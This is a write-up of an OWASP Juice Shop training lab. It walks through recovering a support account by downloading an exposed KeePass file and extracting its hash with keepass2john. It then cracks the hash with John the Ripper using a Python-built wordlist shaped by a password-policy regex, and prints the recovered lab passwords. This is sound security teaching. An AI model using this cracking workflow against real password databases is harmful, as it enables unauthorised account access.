# Lab Objective

**Lab:** [Login Support Team](https://help.owasp-juice.shop/part2/security-misconfiguration.html#log-in-with-the-support-teams-original-user-credentials)  
**Difficulty:** 6 star  
**Objective:** Recover the support team's original credentials by discovering an exposed KeePass database, cracking its master password, and retrieving the stored account credentials.  
**Tools:** John the Ripper, Python, [KeePassXC](https://keepassxc.org/download)

## 1. Discover and Download the Exposed KeePass Database

Open OWASP Juice Shop and browse to the exposed FTP directory:

```text
http://localhost:3000/ftp
```

Identify the KeePass database used by the support team:

```text
incident-support.kdbx
```

Download the file and save it locally as `incident-support.kdbx`.

![1](./images/01-ftp-directory.png)

## 2. Extract the KeePass Hash

Convert the KeePass database into a crackable hash using `keepass2john`:

```bash
keepass2john incident-support.kdbx > incident-support.hash
```

![2](./images/02-extract-hash.png)

## 3. Attempt a Standard Wordlist Attack

Try cracking the hash with a common wordlist first:

```bash
john --wordlist=rockyou.txt incident-support.hash
```

No password was recovered. The master password does not appear in the standard wordlist, so the search space needs to be narrowed using application clues.

![3](./images/03-failed-attempt.png)

## 4. Identify the Password Policy Clue

Search the frontend source files for support-related clues. Searching for `support` in the browser Developer Tools points to `main.js`, where a password validation regex is defined:

```javascript
/(?=.*[a-z])(?=.*[A-Z])(?=.*\d)(?=.*[@$!%*?&])[A-Za-z\d@$!%*?&]{12,30}/
```

Each part enforces a rule:

- `(?=.*[a-z])` — at least one lowercase letter
- `(?=.*[A-Z])` — at least one uppercase letter
- `(?=.*\d)` — at least one digit
- `(?=.*[@$!%*?&])` — at least one special character from `@$!%*?&`
- `[A-Za-z\d@$!%*?&]{12,30}` — only those characters are allowed, with a length of 12–30

This reveals the corporate password policy. The support team's KeePass master password is likely to follow the same policy, so a targeted wordlist built from support-related words, a number/year, and an allowed symbol is a practical next step.

![4](./images/04-password-pattern.png)

## 5. Generate a Custom Password Wordlist

From the `main.js` source, collect support-related keywords and the allowed special characters. Combine them with a numeric range (covering years such as `2022`) and the policy rules from Step 4. Build the wordlist with all component orderings:

```python
from itertools import permutations

words = [
    "OWASP",
    "Shop",
    "Juice",
    "team",
    "password",
    "Support",
    "login",
    "admin",
    "original"
]

symbols = "!@#$%^&*()_+"

with open("support-passwords.txt", "w") as file:
    for word in words:
        for number in range(10000):
            for symbol in symbols:
                parts = (word, str(number), symbol)

                for combination in permutations(parts):
                    password = "".join(combination)
                    file.write(password + "\n")

print("Password wordlist generated successfully.")
```

Run the script:

```bash
python3 generate_passwords.py
```

This produces `support-passwords.txt` containing the candidate passwords.

![5](./images/05-generate-wordlist.png)

## 6. Crack the KeePass Master Password

Run John the Ripper against the generated wordlist:

```bash
john --wordlist=support-passwords.txt incident-support.hash
```

The recovered master password is:

```text
Support2022!
```

![6](./images/06-crack-database.png)

## 7. Unlock the KeePass Database

Open [KeePassXC](https://keepassxc.org/download) and load `incident-support.kdbx`.

Enter the recovered master password:

```text
Support2022!
```

## 8. Retrieve the Support Credentials and Log In

Locate the support team's Juice Shop entry and retrieve the stored credentials:

```text
Email: support@juice-sh.op
Password: J6aVjTgOpRs@?5l!Zkq2AYnCE@RF$P
```

Return to the Juice Shop login page and authenticate with these credentials.

![8](./images/08-retrieve-credentials.png)

---

**Lab Completed Successfully.**

The exposed KeePass database was downloaded from the FTP directory. A standard `rockyou.txt` attack did not recover the master password, so the password generation pattern was identified and a custom wordlist was generated. After cracking the KeePass master password, the support team's stored credentials were retrieved and used to authenticate successfully.